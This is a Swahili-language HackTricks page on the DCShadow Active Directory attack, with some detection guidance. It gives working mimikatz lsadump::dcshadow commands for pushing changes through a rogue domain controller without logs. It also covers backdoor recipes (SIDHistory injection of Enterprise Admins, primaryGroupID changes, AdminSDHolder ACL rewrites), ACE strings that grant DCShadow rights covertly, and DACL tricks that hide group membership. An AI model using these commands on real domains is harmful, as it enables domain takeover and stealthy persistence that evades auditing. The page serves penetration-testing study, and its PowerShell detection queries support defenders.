# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Taarifa za Msingi

Husajili **Kidhibiti Kipya cha Kikoa** katika AD na kukitumia **kusukuma sifa** (SIDHistory, SPNs...) kwenye vitu vilivyobainishwa **bila** kuacha **kumbukumbu** zozote kuhusu **marekebisho**. Unahitaji haki za **DA** na uwe ndani ya **kikoa kikuu**.\
Kumbuka kwamba ukitumia data isiyo sahihi, kumbukumbu mbaya sana zitaonekana.<sup>[[2]](#references)</sup>

Ili kutekeleza shambulio hilo unahitaji nakala 2 za mimikatz. Moja itaanzisha seva za RPC zikiwa na ruhusa za SYSTEM (hapa unapaswa kuonyesha mabadiliko unayotaka kutekeleza), na nakala nyingine itatumika kusukuma thamani:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Kumbuka kwamba **`elevate::token`** haitafanya kazi katika kipindi cha `mimikatz1`, kwa sababu hiyo huinua ruhusa za uzi, lakini tunahitaji kuinua **ruhusa za mchakato**.\
Unaweza pia kuchagua kitu cha "LDAP": `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Unaweza kusukuma mabadiliko hayo ukiwa DA au mtumiaji mwenye ruhusa hizi za chini kabisa:

- Katika **kitu cha kikoa**:
  - _DS-Install-Replica_ (Kuongeza/Kuondoa Nakala katika Kikoa)
  - _DS-Replication-Manage-Topology_ (Kudhibiti Topolojia ya Urudufishaji)
  - _DS-Replication-Synchronize_ (Usawazishaji wa Urudufishaji)
- Kitu cha **Sites** (na vichwa vyake) katika **kontena la Configuration**:
  - _Unda Mtoto na Futa Mtoto_
- Kitu cha **kompyuta iliyosajiliwa kama DC**:
  - _WriteProperty_ (Si Write)
- **Kitu lengwa**:
  - _WriteProperty_ (Si Write)

Unaweza kutumia [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) kumpa mtumiaji asiye na ruhusa hizi (kumbuka kwamba hili litaacha baadhi ya kumbukumbu). Hili lina vizuizi vikali zaidi kuliko kuwa na ruhusa za DA.\
Kwa mfano: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Hii ina maana kwamba jina la mtumiaji _**student1**_ linapoingia kwenye kompyuta _**mcorp-student1**_ lina ruhusa za DCShadow juu ya kitu _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Kutumia DCShadow kuunda milango ya nyuma

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Matumizi mabaya ya kikundi cha msingi, mapengo ya uhesabuji na utambuzi

- `primaryGroupID` ni sifa tofauti na orodha ya `member` ya kikundi. DCShadow/DSInternals zinaweza kuiandika moja kwa moja (kwa mfano, kuweka `primaryGroupID=512` kwa **Wasimamizi wa Kikoa**) bila utekelezaji wa LSASS kwenye mashine, lakini AD bado **humhamisha** mtumiaji: kubadilisha PGID huondoa kila mara uanachama kutoka kwenye kikundi cha awali cha msingi (tabia hiyo hiyo kwa kikundi chochote lengwa), kwa hiyo huwezi kuhifadhi uanachama wa awali katika kikundi cha msingi.<sup>[[1]](#references)</sup>
- Zana za kawaida huzuia kumwondoa mtumiaji kwenye kikundi chake cha sasa cha msingi (`ADUC`, `Remove-ADGroupMember`), kwa hiyo kubadilisha PGID kwa kawaida huhitaji uandishi wa moja kwa moja kwenye saraka (DCShadow/`Set-ADDBPrimaryGroup`).
- Utoaji wa ripoti za uanachama hautoi matokeo yanayolingana:
  - **Hujumuisha** wanachama wanaotokana na kikundi cha msingi: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center.
  - **Huacha** wanachama wanaotokana na kikundi cha msingi: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit inapokagua `member`, `Get-ADUser <user> -Properties memberOf`.
- Ukaguzi wa kujirudia unaweza kukosa wanachama wa kikundi cha msingi ikiwa **kikundi cha msingi chenyewe kimepachikwa ndani ya kikundi kingine** (kwa mfano, PGID ya mtumiaji inaelekeza kwenye kikundi kilichopachikwa ndani ya Domain Admins); `Get-ADGroupMember -Recursive` au vichujio vya LDAP vya kujirudia havitamrudisha mtumiaji huyo isipokuwa urudiaji utatambua vikundi vya msingi waziwazi.
- Mbinu za DACL: washambuliaji wanaweza **kukataa ruhusa ya ReadProperty** kwenye `primaryGroupID` ya mtumiaji (au kwenye sifa ya `member` ya kikundi kwa vikundi visivyolindwa na AdminSDHolder), na hivyo kuficha uanachama halisi kwenye hoja nyingi za PowerShell; `net group` bado itatambua uanachama huo. Vikundi vinavyolindwa na AdminSDHolder vitaweka upya makataa hayo.

Mifano ya utambuzi/ufuatiliaji:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Linganisha vikundi vyenye ruhusa za juu kwa kulinganisha matokeo ya `Get-ADGroupMember` na `Get-ADGroup -Properties member` au ADSI Edit ili kubaini tofauti zinazosababishwa na `primaryGroupID` au sifa zilizofichwa.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - Kutoa ruhusa za DCShadow kwa kutumia DCShadow (bila kumbukumbu za ruhusa zilizobadilishwa)

Tunapaswa kuongeza ACE zifuatazo zenye SID ya mtumiaji wetu mwishoni:<sup>[[2]](#references)</sup>

- Kwenye kitu cha kikoa:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- Kwenye kitu cha kompyuta ya mshambuliaji: `(A;;WP;;;UserSID)`
- Kwenye kitu cha mtumiaji lengwa: `(A;;WP;;;UserSID)`
- Kwenye kitu cha Sites katika kontena la Configuration: `(A;CI;CCDC;;;UserSID)`

Kupata ACE ya sasa ya kitu: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

Katika hali hii unahitaji kufanya **mabadiliko kadhaa**, si moja tu. Katika **kipindi cha mimikatz1** (seva ya RPC), tumia kigezo cha **`/stack` kwa kila badiliko**. Kisha unahitaji kutumia **`/push`** mara moja tu ili kutekeleza mabadiliko yote yaliyowekwa kwenye foleni kutoka kwa seva hasidi.

[**Taarifa zaidi kuhusu DCShadow kwenye ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [TrustedSec - Matukio kuhusu Tabia, Utoaji wa Ripoti na Unyonyaji wa Primary Group](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Maelezo ya DCShadow kwenye ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
